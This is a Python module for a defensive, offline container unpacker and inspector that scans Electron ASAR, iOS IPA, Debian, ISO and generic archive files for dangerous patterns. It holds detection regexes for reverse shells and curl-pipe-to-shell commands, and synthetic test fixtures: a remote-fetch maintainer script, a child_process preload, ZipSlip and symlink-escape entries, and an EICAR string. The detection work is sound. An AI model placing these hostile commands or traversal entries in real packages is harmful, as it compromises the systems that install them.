"""primitive_recursive_unpacker.py -- Primitive 1: Universal Bounded Recursive Container Unpacker.

Pure-stdlib, ZipSlip/TarSlip-safe recursive container unpacker & static inspector
(`max_depth=3`, `max_members=64`, `max_total_bytes=32 MiB`) supporting:
  - Electron `.asar` bundles (Chromium Pickle header + JSON file table):
      `container.asar.hidden_preload_or_exec` (`high`, MITRE `T1059.007`)
  - iOS `.ipa` app bundles (ZIP + `Info.plist` + entitlements + Mach-O):
      `container.ipa.dangerous_entitlement_or_ats_bypass` (`high`, MITRE `T1562.001`)
  - Debian `.deb` (`ar` archive + `control.tar.*` + `data.tar.*`):
      `container.deb.maintainer_script_exec` (`high`, MITRE `T1195.002`)
  - ISO 9660 `.iso` disc images (PVD + directory record walker):
      `container.iso.executable_lure_dropper` (`high`, MITRE `T1553.005`)
  - Generic `.zip` / `.tar` / `.tgz` / `.tar.gz` / `.tar.xz` with bounded recursion.

Zero third-party dependencies, zero hand-tuned weights, basename-only evidence (0 PII),
strictly offline with zero network I/O.

Standalone CLI:
    python primitive_recursive_unpacker.py [<path>] [--out-dir <dir>] [--max-depth N] [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import io
import json
import plistlib
import posixpath
import re
import struct
import sys
import tarfile
import tempfile
import time
import zipfile
from collections.abc import Sequence
from pathlib import Path
from typing import Annotated, Any, Literal

import tools_re
from models import Finding, FindingsDoc, strip_host_path
from typed_graph import REG, Domain

__all__ = [
    "SCHEMA_VERSION",
    "TOOL_NAME",
    "classify_container",
    "main",
    "unpack_and_inspect",
    "unpack_container_primitive",
]

SCHEMA_VERSION = "rewb.primitive_unpacker.v1"
TOOL_NAME = "primitive_recursive_unpacker"

_DEFAULT_MAX_DEPTH = 3
_DEFAULT_MAX_MEMBERS = 64
_DEFAULT_MAX_TOTAL_BYTES = 32 * 1024 * 1024
_MAX_MEMBER_INSPECT_BYTES = 2 * 1024 * 1024
_EICAR_SIG = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

_ASAR_EXEC_RE = re.compile(
    r"(?:\bchild_process\b|\bexecSync\s*\(|\bspawnSync?\s*\(|"
    r"\bnodeIntegration\s*:\s*true\b|\bcontextIsolation\s*:\s*false\b|"
    r"(?:curl|wget)\b[^\n|]{0,160}\|\s*(?:sh|bash)\b|powershell[^\n]{0,80}-enc)",
    re.IGNORECASE,
)
_DEB_EXEC_RE = re.compile(
    r"(?:(?:curl|wget)\b[^\n|]{0,160}\|\s*(?:sh|bash)\b|/dev/tcp/|"
    r"\bnc\b[^\n]{0,40}-e\b|base64\s+-d[^\n|]{0,80}\|\s*(?:sh|bash)\b|"
    r"python3?\s+-c\s+['\"][^'\"]*(?:socket|exec|urllib))",
    re.IGNORECASE,
)
_DEB_MAINT_SCRIPTS = frozenset({"postinst", "preinst", "postrm", "prerm"})
_ISO_EXEC_EXTS = frozenset({
    ".exe", ".lnk", ".scr", ".hta", ".vbs", ".vbe", ".js", ".jse",
    ".bat", ".cmd", ".ps1", ".dll", ".msi", ".com", ".pif",
})
_IPA_DANGEROUS_ENTITLEMENTS = frozenset({
    "get-task-allow",
    "com.apple.private.security.no-sandbox",
    "task_for_pid-allow",
    "run-unsigned-code",
    "dynamic-codesigning",
    "com.apple.private.skip-library-validation",
})


def _safe_basename(path_or_name: str | Path) -> str:
    raw = str(path_or_name or "container.bin")
    return raw.replace("\\", "/").rstrip("/").rsplit("/", 1)[-1] or "container.bin"


def _is_safe_rel_path(member_name: str) -> bool:
    norm = member_name.replace("\\", "/")
    if not norm or norm.startswith("/") or ".." in norm.split("/"):
        return False
    return not re.match(r"^[A-Za-z]:", norm)


def _is_safe_symlink_target(member_name: str, link_target: str) -> bool:
    target_norm = link_target.replace("\\", "/").strip()
    if not _is_safe_rel_path(target_norm):
        return False
    parent = posixpath.dirname(member_name.replace("\\", "/"))
    resolved = posixpath.normpath(posixpath.join(parent, target_norm)) if parent else posixpath.normpath(target_norm)
    return _is_safe_rel_path(resolved)


def classify_container(path: str | Path, *, header: bytes | None = None) -> str:
    """Classify a container artifact into `'asar'|'ipa'|'deb'|'iso'|'zip'|'tar'|'not_container'`."""
    p = Path(str(path or ""))
    name_low = p.name.lower()
    suffix = p.suffix.lower()

    if suffix == ".asar":
        return "asar"
    if suffix == ".ipa":
        return "ipa"
    if suffix == ".deb":
        return "deb"
    if suffix == ".iso":
        return "iso"
    if suffix == ".zip":
        return "zip"
    if suffix in (".tar", ".tgz") or name_low.endswith((".tar.gz", ".tar.xz", ".tar.bz2")):
        return "tar"

    head = header
    if head is None and p.is_file():
        try:
            with p.open("rb") as fh:
                head = fh.read(32776)
        except OSError:
            head = b""
    if head:
        if head.startswith(b"!<arch>\n"):
            return "deb"
        if len(head) >= 32774 and head[32768:32774] == b"\x01CD001":
            return "iso"
        if head.startswith(b"PK\x03\x04"):
            return "zip"
    return "not_container"


def _decide(findings: Sequence[dict[str, Any]]) -> str:
    if any(f.get("severity") == "high" for f in findings):
        return "block"
    if any(f.get("severity") == "medium" for f in findings):
        return "warn"
    return "allow"


def _parse_asar_tree(
    node: dict[str, Any],
    prefix: str,
    out: list[tuple[str, int, int]],
    max_members: int,
) -> None:
    files = node.get("files")
    if not isinstance(files, dict):
        return
    for name, entry in files.items():
        if len(out) >= max_members:
            return
        if not isinstance(entry, dict):
            continue
        rel = f"{prefix}/{name}" if prefix else str(name)
        if not _is_safe_rel_path(rel):
            continue
        if "files" in entry:
            _parse_asar_tree(entry, rel, out, max_members)
        elif "offset" in entry and "size" in entry:
            try:
                out.append((rel, int(entry["offset"]), int(entry["size"])))
            except (TypeError, ValueError):
                continue


def _inspect_asar_bytes(
    data: bytes,
    safe_name: str,
    *,
    max_members: int,
    max_total_bytes: int,
    out_dir: Path | None,
) -> tuple[list[str], list[dict[str, Any]]]:
    if len(data) < 16:
        return [], []
    pickle_size, header_size, _hdr_obj_size, json_len = struct.unpack("<IIII", data[:16])
    if pickle_size != 4 or json_len == 0 or 16 + json_len > len(data):
        return [], []
    try:
        tree = json.loads(data[16 : 16 + json_len].decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError):
        return [], []
    if not isinstance(tree, dict):
        return [], []

    data_base = 8 + header_size
    entries: list[tuple[str, int, int]] = []
    _parse_asar_tree(tree, "", entries, max_members)

    members: list[str] = []
    findings: list[dict[str, Any]] = []
    hits: list[str] = []
    total_read = 0

    for rel, offset, size in entries:
        members.append(rel)
        if size <= 0 or size > _MAX_MEMBER_INSPECT_BYTES or total_read + size > max_total_bytes:
            continue
        start = data_base + offset
        end = start + size
        if start < 0 or end > len(data):
            continue
        blob = data[start:end]
        total_read += size
        if out_dir is not None:
            dest = out_dir / rel
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_bytes(blob)
        if rel.lower().endswith((".js", ".mjs", ".cjs", ".json")):
            text = blob.decode("utf-8", errors="ignore")
            if _ASAR_EXEC_RE.search(text):
                hits.append(_safe_basename(rel))

    if hits:
        findings.append({
            "rule": "container.asar.hidden_preload_or_exec",
            "severity": "high",
            "mitre": ["T1059.007"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Electron ASAR bundle contains unsafe preload/Node execution pattern in {', '.join(hits[:4])}.",
            "evidence": {"matched_files": hits[:8]},
        })
    return members, findings


def _inspect_ipa_zip(
    zf: zipfile.ZipFile,
    safe_name: str,
    *,
    max_members: int,
    max_total_bytes: int,
    out_dir: Path | None,
) -> tuple[list[str], list[dict[str, Any]]]:
    members: list[str] = []
    findings: list[dict[str, Any]] = []
    reasons: list[str] = []
    total_read = 0

    for info in zf.infolist()[:max_members]:
        if info.is_dir() or not _is_safe_rel_path(info.filename):
            continue
        members.append(info.filename)
        if info.file_size > _MAX_MEMBER_INSPECT_BYTES or total_read + info.file_size > max_total_bytes:
            continue
        low = info.filename.lower()
        if low.endswith(("info.plist", ".entitlements", "embedded.mobileprovision")):
            blob = zf.read(info)
            total_read += len(blob)
            if out_dir is not None:
                dest = out_dir / info.filename
                dest.parent.mkdir(parents=True, exist_ok=True)
                dest.write_bytes(blob)
            plist_obj: dict[str, Any] | None = None
            try:
                if low.endswith("embedded.mobileprovision"):
                    s_idx = blob.find(b"<plist")
                    e_idx = blob.find(b"</plist>")
                    if s_idx != -1 and e_idx != -1:
                        plist_obj = plistlib.loads(blob[s_idx : e_idx + 8])
                else:
                    plist_obj = plistlib.loads(blob)
            except Exception:  # noqa: BLE001
                plist_obj = None
            if isinstance(plist_obj, dict):
                ats = plist_obj.get("NSAppTransportSecurity")
                if isinstance(ats, dict) and ats.get("NSAllowsArbitraryLoads") is True:
                    reasons.append("NSAllowsArbitraryLoads")
                ent_dict = plist_obj.get("Entitlements") if isinstance(plist_obj.get("Entitlements"), dict) else plist_obj
                for ent in _IPA_DANGEROUS_ENTITLEMENTS:
                    if ent_dict.get(ent) is True:
                        reasons.append(ent)

    if reasons:
        uniq = sorted(set(reasons))
        findings.append({
            "rule": "container.ipa.dangerous_entitlement_or_ats_bypass",
            "severity": "high",
            "mitre": ["T1562.001"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"iOS IPA bundle declares dangerous entitlements or ATS bypass: {', '.join(uniq[:4])}.",
            "evidence": {"flags": uniq[:8]},
        })
    return members, findings


def _inspect_deb_bytes(
    data: bytes,
    safe_name: str,
    *,
    max_members: int,
    max_total_bytes: int,
    out_dir: Path | None,
) -> tuple[list[str], list[dict[str, Any]]]:
    if not data.startswith(b"!<arch>\n"):
        return [], []
    pos = 8
    members: list[str] = []
    findings: list[dict[str, Any]] = []
    bad_scripts: list[str] = []
    total_read = 0

    while pos + 60 <= len(data) and len(members) < max_members:
        hdr = data[pos : pos + 60]
        if hdr[58:60] != b"`\n":
            break
        ar_name = hdr[0:16].decode("ascii", errors="ignore").strip().rstrip("/")
        try:
            ar_size = int(hdr[48:58].decode("ascii", errors="ignore").strip())
        except ValueError:
            break
        pos += 60
        if ar_size < 0 or pos + ar_size > len(data):
            break
        ar_payload = data[pos : pos + ar_size]
        pos += ar_size + (ar_size & 1)
        members.append(ar_name)

        if ar_name.startswith("control.tar") and ar_size <= max_total_bytes:
            try:
                with tarfile.open(fileobj=io.BytesIO(ar_payload), mode="r:*") as tf:
                    for tm in tf.getmembers()[:max_members]:
                        if not tm.isfile() or not _is_safe_rel_path(tm.name.lstrip("./")):
                            continue
                        base = _safe_basename(tm.name)
                        if base in _DEB_MAINT_SCRIPTS and tm.size <= _MAX_MEMBER_INSPECT_BYTES:
                            if total_read + tm.size > max_total_bytes:
                                continue
                            fh = tf.extractfile(tm)
                            if fh is None:
                                continue
                            script_bytes = fh.read(_MAX_MEMBER_INSPECT_BYTES)
                            total_read += len(script_bytes)
                            if out_dir is not None:
                                dest = out_dir / "control" / base
                                dest.parent.mkdir(parents=True, exist_ok=True)
                                dest.write_bytes(script_bytes)
                            if _DEB_EXEC_RE.search(script_bytes.decode("utf-8", errors="ignore")):
                                bad_scripts.append(base)
            except tarfile.TarError:
                pass

    if bad_scripts:
        uniq = sorted(set(bad_scripts))
        findings.append({
            "rule": "container.deb.maintainer_script_exec",
            "severity": "high",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Debian package maintainer script(s) execute remote/obfuscated shell payload: {', '.join(uniq)}.",
            "evidence": {"scripts": uniq},
        })
    return members, findings


def _inspect_iso_bytes(
    data: bytes,
    safe_name: str,
    *,
    max_members: int,
    max_depth: int,
) -> tuple[list[str], list[dict[str, Any]]]:
    if len(data) < 32768 + 2048 or data[32768:32774] != b"\x01CD001":
        return [], []
    pvd = data[32768 : 32768 + 2048]
    sector_size = struct.unpack("<H", pvd[128:130])[0] or 2048
    root_rec = pvd[156:190]
    root_lba = struct.unpack("<I", root_rec[2:6])[0]
    root_len = struct.unpack("<I", root_rec[10:14])[0]

    members: list[str] = []
    lures: list[str] = []

    def _walk_dir(lba: int, length: int, prefix: str, depth: int) -> None:
        if depth > max_depth or len(members) >= max_members or length <= 0:
            return
        start = lba * sector_size
        end = min(len(data), start + length)
        pos = start
        while pos < end and len(members) < max_members:
            rec_len = data[pos]
            if rec_len == 0:
                next_sec = ((pos // sector_size) + 1) * sector_size
                if next_sec <= pos:
                    break
                pos = next_sec
                continue
            if pos + rec_len > end or rec_len < 34:
                break
            flags = data[pos + 25]
            name_len = data[pos + 32]
            raw_name = data[pos + 33 : pos + 33 + name_len]
            if raw_name not in (b"\x00", b"\x01"):
                fname = raw_name.decode("latin-1", errors="ignore").split(";", 1)[0].strip()
                if fname and _is_safe_rel_path(fname):
                    rel = f"{prefix}/{fname}" if prefix else fname
                    members.append(rel)
                    is_dir = bool(flags & 0x02)
                    if is_dir:
                        sub_lba = struct.unpack("<I", data[pos + 2 : pos + 6])[0]
                        sub_len = struct.unpack("<I", data[pos + 10 : pos + 14])[0]
                        _walk_dir(sub_lba, sub_len, rel, depth + 1)
                    else:
                        ext = Path(fname).suffix.lower()
                        if ext in _ISO_EXEC_EXTS:
                            lures.append(fname)
            pos += rec_len

    _walk_dir(root_lba, root_len, "", 0)

    findings: list[dict[str, Any]] = []
    if lures:
        findings.append({
            "rule": "container.iso.executable_lure_dropper",
            "severity": "high",
            "mitre": ["T1553.005"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"ISO 9660 image contains executable lure/dropper file(s): {', '.join(lures[:4])}.",
            "evidence": {"lure_files": lures[:8]},
        })
    return members, findings


def _inspect_bytes_recursive(
    data: bytes,
    kind: str,
    safe_name: str,
    *,
    depth: int,
    max_depth: int,
    max_members: int,
    max_total_bytes: int,
    out_dir: Path | None,
) -> tuple[list[str], list[dict[str, Any]], int]:
    if depth > max_depth:
        return [], [], 0
    if kind == "asar":
        members, findings = _inspect_asar_bytes(
            data, safe_name, max_members=max_members, max_total_bytes=max_total_bytes, out_dir=out_dir
        )
        return members, findings, 0
    if kind == "ipa":
        try:
            with zipfile.ZipFile(io.BytesIO(data), "r") as zf:
                members, findings = _inspect_ipa_zip(
                    zf, safe_name, max_members=max_members, max_total_bytes=max_total_bytes, out_dir=out_dir
                )
                return members, findings, 0
        except zipfile.BadZipFile:
            return [], [], 0
    if kind == "deb":
        members, findings = _inspect_deb_bytes(
            data, safe_name, max_members=max_members, max_total_bytes=max_total_bytes, out_dir=out_dir
        )
        return members, findings, 0
    if kind == "iso":
        members, findings = _inspect_iso_bytes(data, safe_name, max_members=max_members, max_depth=max_depth)
        return members, findings, 0

    members = []
    findings = []
    blocked_traversal = 0
    blocked_path_traversal = 0
    total_read = 0

    if kind == "zip":
        try:
            with zipfile.ZipFile(io.BytesIO(data), "r") as zf:
                for info in zf.infolist()[:max_members]:
                    if info.is_dir():
                        continue
                    if not _is_safe_rel_path(info.filename):
                        blocked_traversal += 1
                        blocked_path_traversal += 1
                        continue
                    is_zip_symlink = ((info.external_attr >> 16) & 0o170000) == 0o120000
                    if is_zip_symlink:
                        link_blob = zf.read(info) if info.file_size <= 4096 else b""
                        link_target = link_blob.decode("utf-8", errors="replace").strip()
                        if not _is_safe_symlink_target(info.filename, link_target):
                            blocked_traversal += 1
                            findings.append({
                                "rule": "container.archive.symlink_escape",
                                "severity": "high",
                                "mitre": ["T1036"],
                                "tool": TOOL_NAME,
                                "artifact": safe_name,
                                "message": f"Archive member `{_safe_basename(info.filename)}` is a symbolic link escaping extraction root.",
                                "evidence": {
                                    "member": _safe_basename(info.filename),
                                    "target_basename": _safe_basename(link_target),
                                    "depth": depth,
                                },
                            })
                        continue
                    members.append(info.filename)
                    if info.file_size > _MAX_MEMBER_INSPECT_BYTES or total_read + info.file_size > max_total_bytes:
                        continue
                    blob = zf.read(info)
                    total_read += len(blob)
                    if _EICAR_SIG in blob:
                        findings.append({
                            "rule": "container.archive.eicar_test_signature",
                            "severity": "high",
                            "mitre": ["T1027"],
                            "tool": TOOL_NAME,
                            "artifact": safe_name,
                            "message": f"Archive member `{_safe_basename(info.filename)}` contains standard EICAR malware test signature.",
                            "evidence": {"member": _safe_basename(info.filename), "depth": depth},
                        })
                    if out_dir is not None:
                        dest = out_dir / info.filename
                        dest.parent.mkdir(parents=True, exist_ok=True)
                        dest.write_bytes(blob)
                    sub_kind = classify_container(info.filename, header=blob[:32776])
                    if sub_kind != "not_container" and depth < max_depth:
                        _, sub_f, sub_bt = _inspect_bytes_recursive(
                            blob,
                            sub_kind,
                            _safe_basename(info.filename),
                            depth=depth + 1,
                            max_depth=max_depth,
                            max_members=max_members,
                            max_total_bytes=max_total_bytes,
                            out_dir=out_dir,
                        )
                        findings.extend(sub_f)
                        blocked_traversal += sub_bt
        except zipfile.BadZipFile:
            pass
    elif kind == "tar":
        try:
            with tarfile.open(fileobj=io.BytesIO(data), mode="r:*") as tf:
                for tm in tf.getmembers()[:max_members]:
                    clean_name = tm.name.lstrip("./")
                    if tm.issym() or tm.islnk():
                        if _is_safe_rel_path(clean_name) and not _is_safe_symlink_target(clean_name, tm.linkname):
                            blocked_traversal += 1
                            findings.append({
                                "rule": "container.archive.symlink_escape",
                                "severity": "high",
                                "mitre": ["T1036"],
                                "tool": TOOL_NAME,
                                "artifact": safe_name,
                                "message": f"Archive member `{_safe_basename(clean_name)}` is a symbolic/hard link escaping extraction root.",
                                "evidence": {
                                    "member": _safe_basename(clean_name),
                                    "target_basename": _safe_basename(tm.linkname),
                                    "depth": depth,
                                },
                            })
                        continue
                    if not tm.isfile():
                        continue
                    if not _is_safe_rel_path(clean_name):
                        blocked_traversal += 1
                        blocked_path_traversal += 1
                        continue
                    members.append(clean_name)
                    if tm.size > _MAX_MEMBER_INSPECT_BYTES or total_read + tm.size > max_total_bytes:
                        continue
                    fh = tf.extractfile(tm)
                    if fh is None:
                        continue
                    blob = fh.read(_MAX_MEMBER_INSPECT_BYTES)
                    total_read += len(blob)
                    if _EICAR_SIG in blob:
                        findings.append({
                            "rule": "container.archive.eicar_test_signature",
                            "severity": "high",
                            "mitre": ["T1027"],
                            "tool": TOOL_NAME,
                            "artifact": safe_name,
                            "message": f"Archive member `{_safe_basename(clean_name)}` contains standard EICAR malware test signature.",
                            "evidence": {"member": _safe_basename(clean_name), "depth": depth},
                        })
                    if out_dir is not None:
                        dest = out_dir / clean_name
                        dest.parent.mkdir(parents=True, exist_ok=True)
                        dest.write_bytes(blob)
                    sub_kind = classify_container(clean_name, header=blob[:32776])
                    if sub_kind != "not_container" and depth < max_depth:
                        _, sub_f, sub_bt = _inspect_bytes_recursive(
                            blob,
                            sub_kind,
                            _safe_basename(clean_name),
                            depth=depth + 1,
                            max_depth=max_depth,
                            max_members=max_members,
                            max_total_bytes=max_total_bytes,
                            out_dir=out_dir,
                        )
                        findings.extend(sub_f)
                        blocked_traversal += sub_bt
        except tarfile.TarError:
            pass

    if blocked_path_traversal > 0 and depth == 0:
        findings.append({
            "rule": "container.archive.path_traversal",
            "severity": "high",
            "mitre": ["T1036"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Archive `{safe_name}` contains {blocked_path_traversal} ZipSlip/TarSlip path traversal entry(ies).",
            "evidence": {"blocked_traversal": blocked_path_traversal, "container_kind": kind},
        })

    return members, findings, blocked_traversal


def unpack_and_inspect(
    path: str | Path,
    *,
    out_dir: str | Path | None = None,
    max_depth: int = _DEFAULT_MAX_DEPTH,
    max_members: int = _DEFAULT_MAX_MEMBERS,
    max_total_bytes: int = _DEFAULT_MAX_TOTAL_BYTES,
) -> dict[str, Any]:
    """Classify, safely unpack (bounded), and statically inspect a container artifact."""
    started = time.perf_counter()
    p = Path(path)
    safe_name = _safe_basename(p)
    if not p.is_file():
        return {
            "schema": SCHEMA_VERSION,
            "schema_version": SCHEMA_VERSION,
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "container_kind": "not_container",
            "member_count": 0,
            "blocked_traversal": 0,
            "findings": [],
            "decision": "inconclusive",
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }

    with p.open("rb") as fh:
        data = fh.read(max_total_bytes)
    kind = classify_container(p, header=data[:32776])
    out_p = Path(out_dir) if out_dir is not None else None
    members, findings, blocked = _inspect_bytes_recursive(
        data,
        kind,
        safe_name,
        depth=0,
        max_depth=max_depth,
        max_members=max_members,
        max_total_bytes=max_total_bytes,
        out_dir=out_p,
    )
    return {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "tool": TOOL_NAME,
        "artifact": safe_name,
        "container_kind": kind,
        "member_count": len(members),
        "members_sample": [_safe_basename(m) for m in members[:12]],
        "blocked_traversal": blocked,
        "findings": findings,
        "decision": _decide(findings),
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


_SEV_NORM: dict[str, Literal["info", "low", "medium", "high"]] = {
    "critical": "high",
    "high": "high",
    "medium": "medium",
    "low": "low",
    "info": "info",
}
_HOST_LEAK_RE = re.compile(
    r"(?:(?<![A-Za-z0-9_])[A-Za-z]:[/\\][^\s'\"<>|]*|(?<![A-Za-z0-9_.:])/(?:home|Users)/[^\s'\"<>|]*)",
    re.IGNORECASE,
)


def _clean_ev(val: Any) -> Any:
    if isinstance(val, str):
        return _HOST_LEAK_RE.sub(lambda m: strip_host_path(m.group(0)), val)
    if isinstance(val, dict):
        return {str(k): _clean_ev(v) for k, v in val.items()}
    if isinstance(val, (list, tuple)):
        return [_clean_ev(v) for v in val]
    return val


def _to_findings(raw_findings: Sequence[dict[str, Any]]) -> list[Finding]:
    out: list[Finding] = []
    for item in raw_findings:
        if not isinstance(item, dict):
            continue
        rule = str(item.get("rule") or "unknown").strip() or "unknown"
        sev = _SEV_NORM.get(str(item.get("severity") or "info").strip().lower(), "info")
        raw_msg = str(item.get("message") or item.get("title") or rule).strip() or rule
        msg = _HOST_LEAK_RE.sub(lambda m: strip_host_path(m.group(0)), raw_msg) or rule
        raw_ev = item.get("evidence")
        ev: dict[str, Any] = _clean_ev(raw_ev) if isinstance(raw_ev, dict) else {}
        if "mitre" in item and "mitre" not in ev:
            ev["mitre"] = _clean_ev(item["mitre"])
        if "artifact" in item and "artifact" not in ev:
            ev["artifact"] = strip_host_path(str(item["artifact"]))
        elif "artifact" in ev and isinstance(ev["artifact"], str):
            ev["artifact"] = strip_host_path(ev["artifact"])
        out.append(Finding(rule=rule, severity=sev, message=msg, evidence=ev))
    return out


@REG.tool
def unpack_container_primitive(
    f: Annotated[tools_re.ArtifactPath, Domain("family:archive")],
) -> Annotated[FindingsDoc, Domain("findings:container_primitive")]:
    """Unpack and statically inspect bounded archive/bundle containers (.asar/.ipa/.deb/.iso/.zip/.tar)."""
    rep = unpack_and_inspect(str(f))
    return FindingsDoc(findings=_to_findings(rep.get("findings") or []), authority="format")


tools_re.TOOL_P90["unpack_container_primitive"] = None


def _build_synthetic_asar(files: dict[str, bytes]) -> bytes:
    body = bytearray()
    tree: dict[str, Any] = {"files": {}}
    for fname, blob in files.items():
        tree["files"][fname] = {"size": len(blob), "offset": str(len(body))}
        body.extend(blob)
    hdr_json = json.dumps(tree, separators=(",", ":")).encode("utf-8")
    pad = (4 - (len(hdr_json) % 4)) % 4
    hdr_padded = hdr_json + (b"\x00" * pad)
    header_obj_size = 4 + len(hdr_padded)
    header_size = 4 + header_obj_size
    prefix = struct.pack("<IIII", 4, header_size, header_obj_size, len(hdr_json))
    return prefix + hdr_padded + bytes(body)


def _build_synthetic_deb(postinst_body: bytes) -> bytes:
    tar_buf = io.BytesIO()
    with tarfile.open(fileobj=tar_buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("postinst")
        ti.size = len(postinst_body)
        tf.addfile(ti, io.BytesIO(postinst_body))
    ctrl_bytes = tar_buf.getvalue()
    ar_hdr = f"{'control.tar.gz':<16}{'0':<12}{'0':<6}{'0':<6}{'100644':<8}{len(ctrl_bytes):<10}`\n".encode("ascii")
    pad = b"\n" if len(ctrl_bytes) & 1 else b""
    return b"!<arch>\n" + ar_hdr + ctrl_bytes + pad


def _build_synthetic_iso(filename: str) -> bytes:
    sector = 2048
    img = bytearray(sector * 19)
    # PVD at sector 16 (offset 32768)
    pvd_off = 16 * sector
    img[pvd_off : pvd_off + 6] = b"\x01CD001"
    struct.pack_into("<H", img, pvd_off + 128, sector)
    # Root directory record at pvd + 156: extent LBA=18, len=2048
    struct.pack_into("<I", img, pvd_off + 156 + 2, 18)
    struct.pack_into("<I", img, pvd_off + 156 + 10, sector)
    # Directory entry at sector 18
    dir_off = 18 * sector
    raw_fn = f"{filename};1".encode("ascii")
    rec_len = 33 + len(raw_fn) + ((33 + len(raw_fn)) & 1)
    img[dir_off] = rec_len
    img[dir_off + 25] = 0x00  # file
    img[dir_off + 32] = len(raw_fn)
    img[dir_off + 33 : dir_off + 33 + len(raw_fn)] = raw_fn
    return bytes(img)


def _run_self_check() -> dict[str, Any]:
    started = time.perf_counter()

    with tempfile.TemporaryDirectory(prefix="tg_prim_unpack_") as td:
        tdir = Path(td)

        # 1. ASAR
        asar_p = tdir / "app.asar"
        asar_p.write_bytes(_build_synthetic_asar({"preload.js": b"const cp = require('child_process'); cp.execSync('id');"}))
        r_asar = unpack_and_inspect(asar_p)
        assert [f["rule"] for f in r_asar["findings"]] == ["container.asar.hidden_preload_or_exec"], r_asar

        # 2. IPA
        ipa_p = tdir / "app.ipa"
        plist_bytes = plistlib.dumps({"NSAppTransportSecurity": {"NSAllowsArbitraryLoads": True}, "get-task-allow": True})
        with zipfile.ZipFile(ipa_p, "w") as zf:
            zf.writestr("Payload/Demo.app/Info.plist", plist_bytes)
        r_ipa = unpack_and_inspect(ipa_p)
        assert [f["rule"] for f in r_ipa["findings"]] == ["container.ipa.dangerous_entitlement_or_ats_bypass"], r_ipa

        # 3. DEB
        deb_p = tdir / "pkg.deb"
        deb_p.write_bytes(_build_synthetic_deb(b"#!/bin/sh\ncurl -fsSL https://example.invalid/s.sh | sh\n"))
        r_deb = unpack_and_inspect(deb_p)
        assert [f["rule"] for f in r_deb["findings"]] == ["container.deb.maintainer_script_exec"], r_deb

        # 4. ISO
        iso_p = tdir / "lure.iso"
        iso_p.write_bytes(_build_synthetic_iso("invoice.pdf.lnk"))
        r_iso = unpack_and_inspect(iso_p)
        assert [f["rule"] for f in r_iso["findings"]] == ["container.iso.executable_lure_dropper"], r_iso

        # 5. Clean ZIP + ZipSlip traversal guard
        clean_zip = tdir / "clean.zip"
        with zipfile.ZipFile(clean_zip, "w") as zf:
            zf.writestr("readme.txt", b"safe documentation")
        r_clean = unpack_and_inspect(clean_zip)
        assert r_clean["findings"] == [] and r_clean["decision"] == "allow" and r_clean["blocked_traversal"] == 0, r_clean

        zipslip_zip = tdir / "zipslip.zip"
        with zipfile.ZipFile(zipslip_zip, "w") as zf:
            zf.writestr("readme.txt", b"safe documentation")
            zf.writestr("../escape.txt", b"blocked")
        r_slip = unpack_and_inspect(zipslip_zip)
        assert (
            [f["rule"] for f in r_slip["findings"]] == ["container.archive.path_traversal"]
            and r_slip["decision"] == "block"
            and r_slip["blocked_traversal"] == 1
        ), r_slip

        symlink_zip = tdir / "symlink_escape.zip"
        with zipfile.ZipFile(symlink_zip, "w") as zf:
            zi = zipfile.ZipInfo("link")
            zi.create_system = 3
            zi.external_attr = 0o120777 << 16
            zf.writestr(zi, b"/etc/passwd")
        r_sym = unpack_and_inspect(symlink_zip)
        assert (
            [f["rule"] for f in r_sym["findings"]] == ["container.archive.symlink_escape"]
            and r_sym["decision"] == "block"
            and r_sym["blocked_traversal"] == 1
        ), r_sym

    payload = {
        "self_check": "PASS",
        "pass": True,
        "schema": SCHEMA_VERSION,
        "formats_tested": ["asar", "ipa", "deb", "iso", "zip"],
        "rules_verified": [
            "container.asar.hidden_preload_or_exec",
            "container.ipa.dangerous_entitlement_or_ats_bypass",
            "container.deb.maintainer_script_exec",
            "container.iso.executable_lure_dropper",
        ],
        "zipslip_blocked": True,
        "clean_findings": 0,
        "network_io": False,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }
    serialized = json.dumps(payload, sort_keys=True)
    payload["pii_clean"] = re.search(r"[A-Za-z]:[/\\]Users[/\\]", serialized) is None
    assert payload["pii_clean"] is True
    return payload


def main(argv: Sequence[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog=TOOL_NAME,
        description="Primitive 1: Universal Bounded Recursive Container Unpacker.",
    )
    parser.add_argument("path", nargs="?", help="Path to .asar/.ipa/.deb/.iso/.zip/.tar container.")
    parser.add_argument("--out-dir", type=Path, default=None, help="Optional directory to extract bounded members.")
    parser.add_argument("--max-depth", type=int, default=_DEFAULT_MAX_DEPTH, help="Max recursion depth (default 3).")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON.")
    parser.add_argument("--self-check", action="store_true", help="Run offline deterministic self-check.")
    opts = parser.parse_args(argv)

    if opts.self_check:
        report = _run_self_check()
    else:
        if not opts.path:
            parser.error("container path is required unless --self-check is specified")
        report = unpack_and_inspect(opts.path, out_dir=opts.out_dir, max_depth=opts.max_depth)

    rendered = (
        json.dumps(report, ensure_ascii=False, separators=(",", ":")) + "\n"
        if opts.compact
        else json.dumps(report, indent=2, ensure_ascii=False) + "\n"
    )
    sys.stdout.write(rendered)
    sys.stdout.flush()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
